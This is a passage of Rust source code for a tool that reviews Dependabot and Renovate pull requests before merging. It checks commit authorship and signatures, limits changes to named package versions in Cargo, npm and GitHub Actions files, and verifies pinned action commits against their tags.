//! Reviewing the diff of a dependency bot's pull request before the boss merges it (#2529): its
//! manifests and lockfiles change only the packages its title and description name
//! ([`super::updates`]), to the versions they name, and only the bot committed to it.
//!
//! The review reads each file the pull request changes where it branched from its base and at
//! its head ([`Diffs`]), and holds the pull request for its owner when it:
//! - has a commit that isn't the bot's: one GitHub doesn't link to the bot's account, or whose
//!   signature GitHub doesn't verify as its own (`web-flow`) or the bot's. A commit's author
//!   name and email are whatever its writer set, so they count for nothing;
//! - changes a file that isn't a manifest or lockfile it reviews (`Cargo.toml`, `Cargo.lock`,
//!   `package.json`, `package-lock.json`, `npm-shrinkwrap.json`, and GitHub Actions workflows
//!   and `action.yml`), or adds, deletes or renames one, or one it can't read as text;
//! - changes in a manifest anything but the version of a named package's dependency, or in a
//!   workflow anything but a named action's `uses:` reference;
//! - pins a named action to a commit that isn't the commit of the named version's tag in the
//!   action's repository ([`Pin`]): a commit pushed to a fork can be reached through its
//!   parent's name;
//! - changes in a lockfile any package it doesn't name, takes a named one from another source,
//!   or doesn't update it to the version named;
//! - updates a major version, or one it can't read ([`super::judge`]): those wait for their
//!   owner.
//!
//! What it says names paths and packages only as inline code, cut short: they come from the
//! pull request.

use std::collections::{BTreeMap, BTreeSet};
use std::sync::LazyLock;

use anyhow::{Context, Result, bail};
use async_trait::async_trait;
use regex::Regex;
use serde_json::{Map, Value, json};

use super::{BotPull, Github, Update, Verdict, judge};
use crate::github::Repo;
use crate::tracker::{Api, GhApi};

/// The most files a pull request the review passes may change.
pub const MAX_FILES: usize = 20;
/// The most lines, removed and added, a manifest's or workflow's change may have between the
/// lines it leaves as they were at its start and its end.
const MAX_CHANGED_LINES: usize = 400;
/// The most reasons a review gives.
const MAX_HELD: usize = 10;
/// The most packages a reason names.
const MAX_NAMED: usize = 5;
/// The most commits a pull request's workflows may pin for the review to check them against
/// their tags.
const MAX_PINS: usize = 10;

/// A file a pull request changes.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct FileChange {
    pub path: String,
    /// The path it had before, when the pull request renames it.
    pub renamed_from: Option<String>,
    /// Its text where the pull request branched from its base, and at its head: none where it
    /// doesn't exist. Both are none when Proofkin couldn't read it as text.
    pub before: Option<String>,
    pub after: Option<String>,
}

/// What a pull request changes, against where it branched from its base.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct PullDiff {
    /// The commit it was read at, which a merge must match.
    pub head: String,
    /// Its commits.
    pub commits: Vec<Commit>,
    pub files: Vec<FileChange>,
}

/// One of a pull request's commits, as GitHub reports it.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Commit {
    /// The login of the account GitHub links its author to (`dependabot[bot]`): none when it
    /// links none. Never the author name the commit itself gives.
    pub author: Option<String>,
    /// The login of the account GitHub links its committer to: `web-flow` when GitHub made the
    /// commit and signed it with its own key.
    pub committer: Option<String>,
    /// Whether GitHub verified its signature (`verified`, with reason `valid`).
    pub verified: bool,
}

/// A named action's `uses:` reference that a workflow pins to a commit rather than to a tag
/// naming the version: that commit must be the one the version's tag names in the action's
/// repository, since a commit pushed to a fork can be reached through its parent's name.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Pin {
    /// The action's repository, `owner/name`.
    pub repository: String,
    /// The commit it pins.
    pub commit: String,
    /// The tags of the version named, in the order they are looked for (`v4.1.0`, `4.1.0`).
    pub tags: Vec<String>,
    /// The workflow, and the line of its `uses:`.
    pub path: String,
    pub line: usize,
}

/// What the review of a diff found.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Found {
    /// Why it waits for its owner.
    pub held: Vec<String>,
    /// The commits its workflows pin, which [`review_pull`] checks against their tags.
    pub pins: Vec<Pin>,
}

/// Where a pull request's diff is read (GitHub; a fake in tests).
#[async_trait]
pub trait Diffs: Send + Sync {
    /// What pull request `number` of `repo` changes.
    async fn diff(&self, repo: &Repo, number: u64) -> Result<PullDiff>;
    /// The commit that tag `tag` of GitHub repository `action` (`owner/name`) names, through
    /// any annotated tags, read with `repo`'s account: none when it has no such tag.
    async fn tag_commit(&self, repo: &Repo, action: &str, tag: &str) -> Result<Option<String>>;
}

/// A bot's pull request reviewed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Reviewed {
    /// The commit reviewed: a merge must match it.
    pub head: String,
    /// Why it waits for its owner: none when the boss may merge it.
    pub held: Vec<String>,
}

impl Reviewed {
    /// Whether the boss may merge it at [`Reviewed::head`].
    pub fn clean(&self) -> bool {
        self.held.is_empty()
    }
}

/// The bot whose GitHub App account has login `login` as GitHub's REST API says it
/// (`dependabot[bot]`): no user's login holds brackets.
fn bot_account(login: &str) -> Option<&'static str> {
    login
        .strip_suffix("[bot]")
        .and_then(|_| crate::plan::superseded::bot(login))
}

/// Reviews the diff of pull request `pull` of `repo`, which Dependabot or Renovate opened (see
/// the module's docs), and checks each commit its workflows pin against its tag. Fails when it
/// isn't a bot's, or its diff can't be read.
pub async fn review_pull(host: &dyn Diffs, repo: &Repo, pull: &BotPull) -> Result<Reviewed> {
    let Some(bot) = pull.bot() else {
        bail!(
            "{}#{} isn't a Dependabot or Renovate pull request",
            repo.slug,
            pull.number
        );
    };
    let diff = host.diff(repo, pull.number).await?;
    let mut held = Vec::new();
    let named = match judge(&pull.title, &pull.body) {
        Verdict::Take(updates) => updates,
        Verdict::Wait(why) => {
            held.push(format!("it waits for its owner: {why}"));
            super::updates(&pull.title, &pull.body).unwrap_or_default()
        }
    };
    let found = review(bot, &named, &diff);
    held.extend(found.held);
    held.extend(pinned(host, repo, &found.pins).await);
    held.dedup();
    held.truncate(MAX_HELD);
    Ok(Reviewed {
        head: diff.head,
        held,
    })
}

/// Why the commits `pins` name wait for their owner: each must be the commit its version's tag
/// names in its action's repository.
async fn pinned(host: &dyn Diffs, repo: &Repo, pins: &[Pin]) -> Vec<String> {
    if pins.len() > MAX_PINS {
        return vec![format!(
            "it pins {} actions to commits, more than the {MAX_PINS} Proofkin checks",
            pins.len()
        )];
    }
    let mut held = Vec::new();
    for pin in pins {
        let pinned = format!(
            "{} pins {} to {}",
            code(&pin.path),
            code(&pin.repository),
            code(pin.commit.get(..12).unwrap_or(&pin.commit))
        );
        let mut tagged = None;
        let mut failed = false;
        for tag in &pin.tags {
            match host.tag_commit(repo, &pin.repository, tag).await {
                Ok(Some(commit)) => {
                    tagged = Some((tag, commit));
                    break;
                }
                Ok(None) => {}
                Err(_) => {
                    failed = true;
                    break;
                }
            }
        }
        let line = pin.line;
        match tagged {
            Some((_, commit)) if commit.eq_ignore_ascii_case(&pin.commit) => {}
            Some((tag, _)) => held.push(format!(
                "{pinned}, which isn't the commit of its tag {} (line {line})",
                code(tag)
            )),
            None if failed => held.push(format!(
                "{pinned}: Proofkin couldn't read its tag to check it's that commit (line {line})"
            )),
            None => held.push(format!(
                "{pinned}, but it has no tag {} (line {line})",
                pin.tags
                    .iter()
                    .map(|tag| code(tag))
                    .collect::<Vec<_>>()
                    .join(" or ")
            )),
        }
    }
    held
}

/// Why `diff`, of a pull request `bot` opened to update `named`, waits for its owner, and the
/// commits its workflows pin, which [`review_pull`] checks: nothing held when it changes only
/// what it names (see the module's docs).
pub fn review(bot: &str, named: &[Update], diff: &PullDiff) -> Found {
    let mut found = Found::default();
    let held = &mut found.held;
    if diff.commits.is_empty() {
        held.push("it has no commits".to_owned());
    }
    let others: BTreeSet<String> = diff
        .commits
        .iter()
        .filter(|commit| commit.author.as_deref().and_then(bot_account) != Some(bot))
        .map(|commit| match &commit.author {
            Some(author) => code(author),
            None => "someone GitHub links to no account".to_owned(),
        })
        .collect();
    if !others.is_empty() {
        held.push(format!(
            "it has commits by {}, beyond {bot}'s",
            listed(others.into_iter().collect())
        ));
    }
    let unsigned = diff
        .commits
        .iter()
        .filter(|commit| {
            let signer = commit.committer.as_deref();
            !commit.verified
                || !(signer == Some("web-flow") || signer.and_then(bot_account) == Some(bot))
        })
        .count();
    if unsigned > 0 {
        held.push(format!(
            "{unsigned} of its commits {} no signature GitHub verifies as its own or {bot}'s",
            if unsigned == 1 { "has" } else { "have" }
        ));
    }
    if diff.files.is_empty() {
        held.push("it changes no files".to_owned());
    } else if diff.files.len() > MAX_FILES {
        held.push(format!(
            "it changes {} files, more than the {MAX_FILES} Proofkin reviews",
            diff.files.len()
        ));
    } else if named.is_empty() {
        held.push("Proofkin couldn't read which packages it updates".to_owned());
    } else {
        for file in &diff.files {
            held.extend(review_file(named, file, &mut found.pins));
        }
    }
    found.held.truncate(MAX_HELD);
    found
}

/// `text`, which a pull request gave, as inline code: on one line, without backticks, cut short.
fn code(text: &str) -> String {
    let kept: String = text
        .chars()
        .filter(|c| !c.is_control())
        .map(|c| if c == '`' { '\'' } else { c })
        .take(80)
        .collect();
    format!("`{kept}`")
}

/// `names`, joined, at most [`MAX_NAMED`] of them.
fn listed(names: Vec<String>) -> String {
    let more = names.len().saturating_sub(MAX_NAMED);
    let mut said = names
        .into_iter()
        .take(MAX_NAMED)
        .collect::<Vec<_>>()
        .join(", ");
    if more > 0 {
        said.push_str(&format!(" and {more} more"));
    }
    said
}

/// The update of `package` among `named`.
fn find<'a>(named: &'a [Update], package: &str) -> Option<&'a Update> {
    named
        .iter()
        .find(|update| update.package.eq_ignore_ascii_case(package))
}

/// Whether `version`, as a manifest or lockfile writes it, is `to` or names it with fewer
/// numbers (`0.42` for `0.42.0`).
fn fits(version: &str, to: &str) -> bool {
    let version: Vec<&str> = version.trim_start_matches(['v', 'V']).split('.').collect();
    let to: Vec<&str> = to.trim_start_matches(['v', 'V']).split('.').collect();
    version.len() <= to.len() && version.iter().zip(&to).all(|(a, b)| a == b)
}

/// The kinds of files the review reads.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Kind {
    CargoManifest,
    CargoLock,
    NpmManifest,
    NpmLock,
    Workflow,
}

impl Kind {
    fn of(path: &str) -> Option<Self> {
        let name = path.rsplit('/').next().unwrap_or(path);
        let yaml = name.ends_with(".yml") || name.ends_with(".yaml");
        Some(match name {
            "Cargo.toml" => Self::CargoManifest,
            "Cargo.lock" => Self::CargoLock,
            "package.json" => Self::NpmManifest,
            "package-lock.json" | "npm-shrinkwrap.json" => Self::NpmLock,
            "action.yml" | "action.yaml" => Self::Workflow,
            _ if yaml && path.starts_with(".github/workflows/") => Self::Workflow,
            _ => return None,
        })
    }
}

/// Why the change to `file` waits for its owner; the commits its workflow pins go to `pins`.
fn review_file(named: &[Update], file: &FileChange, pins: &mut Vec<Pin>) -> Vec<String> {
    let path = code(&file.path);
    if let Some(from) = &file.renamed_from {
        return vec![format!("it renames {} to {path}", code(from))];
    }
    let (before, after) = match (&file.before, &file.after) {
        (Some(before), Some(after)) => (before, after),
        (None, None) => return vec![format!("Proofkin couldn't read {path} as text")],
        (None, Some(_)) => return vec![format!("it adds {path}")],
        (Some(_), None) => return vec![format!("it deletes {path}")],
    };
    let Some(kind) = Kind::of(&file.path) else {
        return vec![format!(
            "it changes {path}, which isn't a manifest or lockfile Proofkin reviews"
        )];
    };
    let problems = match kind {
        Kind::CargoManifest => cargo_manifest(named, before, after),
        Kind::CargoLock => cargo_lock(named, before, after),
        Kind::NpmManifest => json_file(before, after, |b, a, p| npm_entry(named, b, a, p)),
        Kind::NpmLock => json_file(before, after, |b, a, p| npm_lock(named, b, a, p)),
        Kind::Workflow => workflow(named, &file.path, before, after, pins),
    };
    problems
        .into_iter()
        .map(|problem| format!("{path} {problem}"))
        .collect()
}

/// The lines `after` changes of `before`, in runs: the indexes of the lines each removes from
/// `before` and adds in `after`. None when it changes too many to review.
fn hunks(before: &[&str], after: &[&str]) -> Option<Vec<(Vec<usize>, Vec<usize>)>> {
    let start = before.iter().zip(after).take_while(|(b, a)| b == a).count();
    let end = before[start..]
        .iter()
        .rev()
        .zip(after[start..].iter().rev())
        .take_while(|(b, a)| b == a)
        .count();
    let (old, new) = (
        &before[start..before.len() - end],
        &after[start..after.len() - end],
    );
    if old.len() + new.len() > MAX_CHANGED_LINES {
        return None;
    }
    // The longest common subsequence of what's left, from each pair of positions on.
    let width = new.len() + 1;
    let mut common = vec![0u16; (old.len() + 1) * width];
    for i in (0..old.len()).rev() {
        for j in (0..new.len()).rev() {
            common[i * width + j] = if old[i] == new[j] {
                common[(i + 1) * width + j + 1] + 1
            } else {
                common[(i + 1) * width + j].max(common[i * width + j + 1])
            };
        }
    }
    let mut runs = Vec::new();
    let mut run: (Vec<usize>, Vec<usize>) = (Vec::new(), Vec::new());
    let (mut i, mut j) = (0, 0);
    while i < old.len() || j < new.len() {
        if i < old.len() && j < new.len() && old[i] == new[j] {
            if !run.0.is_empty() || !run.1.is_empty() {
                runs.push(std::mem::take(&mut run));
            }
            i += 1;
            j += 1;
        } else if j == new.len()
            || (i < old.len() && common[(i + 1) * width + j] >= common[i * width + j + 1])
        {
            run.0.push(start + i);
            i += 1;
        } else {
            run.1.push(start + j);
            j += 1;
        }
    }
    if !run.0.is_empty() || !run.1.is_empty() {
        runs.push(run);
    }
    Some(runs)
}

/// Each line `after` changes of `before`, as the indexes of the line it was and the line it is;
/// or why not, for the runs of lines that don't pair up.
fn paired(before: &[&str], after: &[&str]) -> Result<Vec<(usize, usize)>, Vec<String>> {
    let Some(runs) = hunks(before, after) else {
        return Err(vec!["changes too many lines to review".to_owned()]);
    };
    let mut pairs = Vec::new();
    let mut problems = Vec::new();
    for (removed, added) in runs {
        if removed.len() == added.len() {
            pairs.extend(removed.into_iter().zip(added));
        } else {
            let line = added.first().or(removed.first()).map_or(0, |at| at + 1);
            problems.push(format!(
                "removes {} lines and adds {} (line {line}): it may change only versions",
                removed.len(),
                added.len()
            ));
        }
    }
    if problems.is_empty() {
        Ok(pairs)
    } else {
        Err(problems)
    }
}

/// A version in quotes, with the operators before it (`"^7.0.6"`, `"0.42"`).
static QUOTED_VERSION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#""([~^=<>]{0,2}\s*)(v?[0-9]+(?:\.[0-9]+)*(?:[-+][0-9A-Za-z.-]+)?)""#)
        .expect("valid regex")
});

/// Whether line `new` is line `old` with only its quoted versions changed, each to one that fits
/// `to`: why not, for package `package`.
fn versioned(package: &str, old: &str, new: &str, to: &str) -> Result<(), String> {
    let masked = |line: &str| {
        QUOTED_VERSION
            .replace_all(line, "\"${1}\u{0}\"")
            .into_owned()
    };
    if masked(old) != masked(new) {
        return Err(format!(
            "changes more than the version of {}",
            code(package)
        ));
    }
    let versions: Vec<String> = QUOTED_VERSION
        .captures_iter(new)
        .map(|found| found[2].to_owned())
        .collect();
    if versions.is_empty() || !versions.iter().all(|version| fits(version, to)) {
        return Err(format!("doesn't update {} to {to}", code(package)));
    }
    Ok(())
}

static TOML_HEADER: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^\[\[?\s*([^\]]+?)\s*\]\]?\s*(?:#.*)?$").expect("valid regex"));
static DEPENDENCIES: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^(?:.+\.)?(?:dev-|build-)?dependencies$").expect("valid regex"));
static DEPENDENCY_TABLE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"^(?:.+\.)?(?:dev-|build-)?dependencies\."?([A-Za-z0-9_-]+)"?$"#)
        .expect("valid regex")
});
static TOML_KEY: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"^\s*"?([A-Za-z0-9_-]+)"?\s*="#).expect("valid regex"));
static RENAMED: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"\bpackage\s*=\s*"([^"]+)""#).expect("valid regex"));

/// The TOML table each of `lines` is in.
fn sections(lines: &[&str]) -> Vec<String> {
    let mut at = String::new();
    lines
        .iter()
        .map(|line| {
            if let Some(header) = TOML_HEADER.captures(line.trim()) {
                at = header[1].to_owned();
            }
            at.clone()
        })
        .collect()
}

/// Why the change from `before` to `after` of a `Cargo.toml` waits for its owner: each line it
/// changes must be a named package's dependency, or the `version` of its own table, with only
/// its version changed.
fn cargo_manifest(named: &[Update], before: &str, after: &str) -> Vec<String> {
    let (old, new): (Vec<&str>, Vec<&str>) = (before.lines().collect(), after.lines().collect());
    let pairs = match paired(&old, &new) {
        Ok(pairs) => pairs,
        Err(problems) => return problems,
    };
    let (old_at, new_at) = (sections(&old), sections(&new));
    let mut problems = Vec::new();
    for (r, a) in pairs {
        if let Err(why) = cargo_line(named, &old_at[r], old[r], &new_at[a], new[a]) {
            problems.push(format!("{why} (line {})", a + 1));
        }
    }
    problems
}

fn cargo_line(
    named: &[Update],
    old_at: &str,
    old: &str,
    new_at: &str,
    new: &str,
) -> Result<(), String> {
    if old_at != new_at {
        return Err("moves a line to another table".to_owned());
    }
    let key = TOML_KEY.captures(new).map(|found| found[1].to_owned());
    let package = if DEPENDENCIES.is_match(new_at) {
        let renamed = RENAMED.captures(new).map(|found| found[1].to_owned());
        renamed.or(key)
    } else if let Some(table) = DEPENDENCY_TABLE.captures(new_at)
        && key.as_deref() == Some("version")
    {
        Some(table[1].to_owned())
    } else {
        None
    };
    let Some(package) = package else {
        return Err("changes a line that isn't a dependency's version".to_owned());
    };
    let Some(update) = find(named, &package) else {
        return Err(format!(
            "changes {}, which the pull request doesn't name",
            code(&package)
        ));
    };
    versioned(&package, old, new, &update.to)
}

/// A `Cargo.lock`'s lines that aren't a package's, and each package's entries by name.
struct CargoLock {
    rest: Vec<String>,
    packages: BTreeMap<String, Vec<String>>,
}

impl CargoLock {
    fn read(text: &str) -> Self {
        let mut rest = Vec::new();
        let mut packages: BTreeMap<String, Vec<String>> = BTreeMap::new();
        let mut entry: Option<Vec<String>> = None;
        let mut close = |entry: Option<Vec<String>>| {
            if let Some(lines) = entry {
                let name = lines
                    .iter()
                    .find_map(|line| field(line, "name"))
                    .unwrap_or_default();
                packages.entry(name).or_default().push(lines.join("\n"));
            }
        };
        for line in text.lines().map(str::trim_end) {
            if line == "[[package]]" {
                close(entry.replace(Vec::new()));
            } else if line.starts_with('[') {
                close(entry.take());
                rest.push(line.to_owned());
            } else if let Some(lines) = &mut entry {
                if !line.is_empty() {
                    lines.push(line.to_owned());
                }
            } else {
                rest.push(line.to_owned());
            }
        }
        close(entry);
        for entries in packages.values_mut() {
            entries.sort();
        }
        Self { rest, packages }
    }
}

/// The value of a lockfile's `key = "value"` line.
fn field(line: &str, key: &str) -> Option<String> {
    let (k, value) = line.split_once('=')?;
    (k.trim() == key).then(|| value.trim().trim_matches('"').to_owned())
}

/// Why the change from `before` to `after` of a `Cargo.lock` waits for its owner: it may change
/// only the named packages' entries, which must keep their sources and hold the version named.
fn cargo_lock(named: &[Update], before: &str, after: &str) -> Vec<String> {
    let (old, new) = (CargoLock::read(before), CargoLock::read(after));
    let mut problems = Vec::new();
    if old.rest != new.rest {
        problems.push("changes more than its packages".to_owned());
    }
    let sources = |entries: &[String]| -> BTreeSet<Option<String>> {
        entries
            .iter()
            .map(|entry| entry.lines().find_map(|line| field(line, "source")))
            .collect()
    };
    let names: BTreeSet<&String> = old.packages.keys().chain(new.packages.keys()).collect();
    let mut others = Vec::new();
    let none = Vec::new();
    for name in names {
        let (was, is) = (
            old.packages.get(name).unwrap_or(&none),
            new.packages.get(name).unwrap_or(&none),
        );
        if was == is {
            continue;
        }
        let Some(update) = find(named, name) else {
            others.push(code(name));
            continue;
        };
        if was.is_empty() || !sources(is).is_subset(&sources(was)) {
            problems.push(format!("takes {} from another source", code(name)));
        }
        let to = update.to.trim_start_matches(['v', 'V']);
        let updated = is.iter().any(|entry| {
            entry
                .lines()
                .any(|line| field(line, "version").as_deref() == Some(to))
        });
        if !updated {
            problems.push(format!("doesn't update {} to {to}", code(name)));
        }
    }
    if !others.is_empty() {
        problems.push(format!(
            "also changes {}, which the pull request doesn't name",
            listed(others)
        ));
    }
    problems
}

/// Why the change from `before` to `after` of a JSON file waits for its owner, as `check` says
/// of their values.
fn json_file(
    before: &str,
    after: &str,
    check: impl FnOnce(&Value, &Value, &mut Vec<String>),
) -> Vec<String> {
    match (
        serde_json::from_str::<Value>(before),
        serde_json::from_str::<Value>(after),
    ) {
        (Ok(before), Ok(after)) => {
            let mut problems = Vec::new();
            check(&before, &after, &mut problems);
            problems
        }
        _ => vec!["isn't JSON Proofkin can read".to_owned()],
    }
}

/// The maps of a `package.json`, or of a package in a lockfile, that name its dependencies.
const NPM_DEPENDENCIES: [&str; 4] = [
    "dependencies",
    "devDependencies",
    "peerDependencies",
    "optionalDependencies",
];

/// Whether `old` and `new`, a `package.json` or a lockfile's entry of a workspace, differ only in
/// their named dependencies' versions: why not, in `problems`.
fn npm_entry(named: &[Update], old: &Value, new: &Value, problems: &mut Vec<String>) {
    let empty = Map::new();
    let (old, new) = (
        old.as_object().unwrap_or(&empty),
        new.as_object().unwrap_or(&empty),
    );
    let keys: BTreeSet<&String> = old.keys().chain(new.keys()).collect();
    for key in keys {
        let (was, is) = (old.get(key), new.get(key));
        if was == is {
            continue;
        }
        let (true, Some(Value::Object(was)), Some(Value::Object(is))) =
            (NPM_DEPENDENCIES.contains(&key.as_str()), was, is)
        else {
            problems.push(format!("changes its {}", code(key)));
            continue;
        };
        let packages: BTreeSet<&String> = was.keys().chain(is.keys()).collect();
        for package in packages {
            let (from, to) = (was.get(package), is.get(package));
            if from == to {
                continue;
            }
            let Some(update) = find(named, package) else {
                problems.push(format!(
                    "changes {}, which the pull request doesn't name",
                    code(package)
                ));
                continue;
            };
            let checked = match (from.and_then(Value::as_str), to.and_then(Value::as_str)) {
                (Some(from), Some(to)) => versioned(
                    package,
                    &format!("\"{from}\""),
                    &format!("\"{to}\""),
                    &update.to,
                ),
                _ => Err(format!("adds or removes {}", code(package))),
            };
            if let Err(why) = checked {
                problems.push(why);
            }
        }
    }
}

/// A package-lock's entries, by where they are, with their package's name: none for the root and
/// workspaces. `packages` maps paths (`node_modules/a/node_modules/b`) to entries, and the older
/// `dependencies` nests them.
fn npm_packages(lock: &Value) -> BTreeMap<String, (Option<String>, Value)> {
    fn nested(at: &str, tree: &Value, found: &mut BTreeMap<String, (Option<String>, Value)>) {
        for (name, entry) in tree.as_object().into_iter().flatten() {
            let path = format!("{at}/{name}");
            let mut kept = entry.clone();
            if let Some(fields) = kept.as_object_mut() {
                fields.remove("dependencies");
            }
            found.insert(path.clone(), (Some(name.clone()), kept));
            nested(&path, &entry["dependencies"], found);
        }
    }
    let mut found = BTreeMap::new();
    for (path, entry) in lock["packages"].as_object().into_iter().flatten() {
        let name = path
            .rsplit_once("node_modules/")
            .map(|(_, name)| name.to_owned());
        found.insert(format!("packages:{path}"), (name, entry.clone()));
    }
    nested("dependencies:", &lock["dependencies"], &mut found);
    found
}

/// The scheme and host of URL `url` (`https://registry.npmjs.org`).
fn origin(url: &str) -> Option<&str> {
    let (scheme, rest) = url.split_once("://")?;
    let host = rest.split('/').next()?;
    Some(&url[..scheme.len() + 3 + host.len()])
}

/// Whether `old` and `new`, a `package-lock.json`, differ only in the named packages' entries,
/// which must come from the registry they came from and hold the version named, and in their
/// workspaces' named dependencies' versions: why not, in `problems`.
fn npm_lock(named: &[Update], old: &Value, new: &Value, problems: &mut Vec<String>) {
    let (Some(old_fields), Some(new_fields)) = (old.as_object(), new.as_object()) else {
        problems.push("isn't a lockfile Proofkin can read".to_owned());
        return;
    };
    let keys: BTreeSet<&String> = old_fields.keys().chain(new_fields.keys()).collect();
    for key in keys {
        if !matches!(key.as_str(), "packages" | "dependencies") && old.get(key) != new.get(key) {
            problems.push(format!("changes its {}", code(key)));
        }
    }
    let (was, is) = (npm_packages(old), npm_packages(new));
    let mut origins: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
    for (name, entry) in was.values() {
        if let (Some(name), Some(at)) = (name, entry["resolved"].as_str().and_then(origin)) {
            origins
                .entry(name.to_ascii_lowercase())
                .or_default()
                .insert(at.to_owned());
        }
    }
    let paths: BTreeSet<&String> = was.keys().chain(is.keys()).collect();
    let mut others = BTreeSet::new();
    let mut elsewhere = BTreeSet::new();
    // Whether an entry of each named package that changed holds the version named.
    let mut updated: BTreeMap<String, bool> = BTreeMap::new();
    for path in paths {
        let (from, to) = (was.get(path), is.get(path));
        if from == to {
            continue;
        }
        let Some(name) = from.or(to).and_then(|(name, _)| name.clone()) else {
            match (from, to) {
                (Some((_, from)), Some((_, to))) => npm_entry(named, from, to, problems),
                _ => problems.push(format!(
                    "adds or removes workspace {}",
                    code(path.trim_start_matches("packages:"))
                )),
            }
            continue;
        };
        let Some(update) = find(named, &name) else {
            others.insert(code(&name));
            continue;
        };
        let Some((_, entry)) = to else { continue };
        if let Some(resolved) = entry["resolved"].as_str() {
            let known = origins.get(&name.to_ascii_lowercase());
            let fine = origin(resolved).is_some_and(|at| {
                at == "https://registry.npmjs.org" || known.is_some_and(|known| known.contains(at))
            });
            if !fine {
                elsewhere.insert(code(&name));
            }
        }
        let version = entry["version"].as_str().unwrap_or_default();
        let holds = version.trim_start_matches(['v', 'V']) == update.to.trim_start_matches('v');
        *updated.entry(update.package.clone()).or_default() |= holds;
    }
    for name in elsewhere {
        problems.push(format!("takes {name} from another source"));
    }
    for (package, holds) in updated {
        if !holds {
            let to = find(named, &package).map_or("", |update| update.to.as_str());
            problems.push(format!("doesn't update {} to {to}", code(&package)));
        }
    }
    if !others.is_empty() {
        problems.push(format!(
            "also changes {}, which the pull request doesn't name",
            listed(others.into_iter().collect())
        ));
    }
}

/// A workflow's `uses:` line: what comes before the action, the action, its reference and its
/// comment.
static USES: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^(\s*(?:-\s+)?uses:\s*)([^@\s#]+)@([^\s#]+)(?:\s+#\s*(.*?))?\s*$")
        .expect("valid regex")
});

/// Why the change from `before` to `after` of GitHub Actions workflow `path` waits for its
/// owner: each line it changes must be a named action's `uses:`, with only its reference (and
/// the version in its comment) changed, to the version named. A reference to a commit goes to
/// `pins`, to be checked against the version's tag: its comment proves nothing.
fn workflow(
    named: &[Update],
    path: &str,
    before: &str,
    after: &str,
    pins: &mut Vec<Pin>,
) -> Vec<String> {
    let (old, new): (Vec<&str>, Vec<&str>) = (before.lines().collect(), after.lines().collect());
    let pairs = match paired(&old, &new) {
        Ok(pairs) => pairs,
        Err(problems) => return problems,
    };
    let mut problems = Vec::new();
    for (r, a) in pairs {
        let line = a + 1;
        let (Some(was), Some(is)) = (USES.captures(old[r]), USES.captures(new[a])) else {
            problems.push(format!(
                "changes a line other than an action's `uses:` (line {line})"
            ));
            continue;
        };
        if was[1] != is[1] || was[2] != is[2] {
            problems.push(format!("changes which action it uses (line {line})"));
            continue;
        }
        let action = &is[2];
        let repository = action.split('/').take(2).collect::<Vec<_>>().join("/");
        let Some(update) = find(named, action).or_else(|| find(named, &repository)) else {
            problems.push(format!(
                "changes {}, which the pull request doesn't name (line {line})",
                code(action)
            ));
            continue;
        };
        let to = &update.to;
        let close = |version: &str| fits(version, to) || fits(to, version);
        let reference = &is[3];
        if close(reference) {
            continue;
        }
        if commit_id(reference) {
            let bare = to.trim_start_matches(['v', 'V']);
            pins.push(Pin {
                repository,
                commit: reference.to_owned(),
                tags: vec![format!("v{bare}"), bare.to_owned()],
                path: path.to_owned(),
                line,
            });
        } else {
            problems.push(format!(
                "doesn't update {} to {to} (line {line})",
                code(action)
            ));
        }
    }
    problems
}

/// Whether `reference` names a commit by its full id.
fn commit_id(reference: &str) -> bool {
    matches!(reference.len(), 40 | 64) && reference.chars().all(|c| c.is_ascii_hexdigit())
}

/// A commit's SHA in GitHub's answer `value`.
fn sha(value: &Value) -> Result<String> {
    let sha = value.as_str().unwrap_or_default();
    anyhow::ensure!(
        sha.len() >= 7 && sha.chars().all(|c| c.is_ascii_hexdigit()),
        "GitHub didn't say which commit"
    );
    Ok(sha.to_owned())
}

/// A blob's text in GitHub's answer `blob`: `Ok(None)` when it doesn't exist, `Err` when it
/// isn't text Proofkin can read whole.
fn blob_text(blob: &Value) -> Result<Option<String>, ()> {
    if blob.is_null() {
        return Ok(None);
    }
    if blob["isBinary"] == json!(true) || blob["isTruncated"] == json!(true) {
        return Err(());
    }
    blob["text"]
        .as_str()
        .map(|text| Some(text.to_owned()))
        .ok_or(())
}

#[async_trait]
impl Diffs for Github<'_> {
    /// Reads the pull request's head and base, compares them for where it branched, its commits
    /// and its files, and reads each file at both ends, unless it changes more than
    /// [`MAX_FILES`].
    async fn diff(&self, repo: &Repo, number: u64) -> Result<PullDiff> {
        let cli = crate::repo_account::Cli::gh();
        let creds =
            crate::repo_account::github_for(self.profile, &repo.host, &repo.slug, &cli).await?;
        let api = GhApi::new(creds);
        let slug = &repo.slug;
        let pull = api
            .rest("GET", &format!("repos/{slug}/pulls/{number}"), None)
            .await
            .with_context(|| format!("reading {slug}#{number}"))?;
        let head = sha(&pull["head"]["sha"])?;
        let base = sha(&pull["base"]["sha"])?;
        let compared = api
            .rest(
                "GET",
                &format!("repos/{slug}/compare/{base}...{head}"),
                None,
            )
            .await
            .with_context(|| format!("comparing {slug}#{number} with its base"))?;
        let branched = sha(&compared["merge_base_commit"]["sha"])?;
        let commits = compared["commits"].as_array().cloned().unwrap_or_default();
        let login = |account: &Value| account["login"].as_str().map(str::to_owned);
        let mut commits: Vec<Commit> = commits
            .iter()
            .map(|commit| {
                let verification = &commit["commit"]["verification"];
                Commit {
                    author: login(&commit["author"]),
                    committer: login(&commit["committer"]),
                    verified: verification["verified"] == json!(true)
                        && verification["reason"] == "valid",
                }
            })
            .collect();
        let total = compared["total_commits"].as_u64().unwrap_or(0) as usize;
        commits.extend(std::iter::repeat_n(
            Commit::default(),
            total.saturating_sub(commits.len()),
        ));
        let mut files: Vec<FileChange> = compared["files"]
            .as_array()
            .into_iter()
            .flatten()
            .map(|file| FileChange {
                path: file["filename"].as_str().unwrap_or_default().to_owned(),
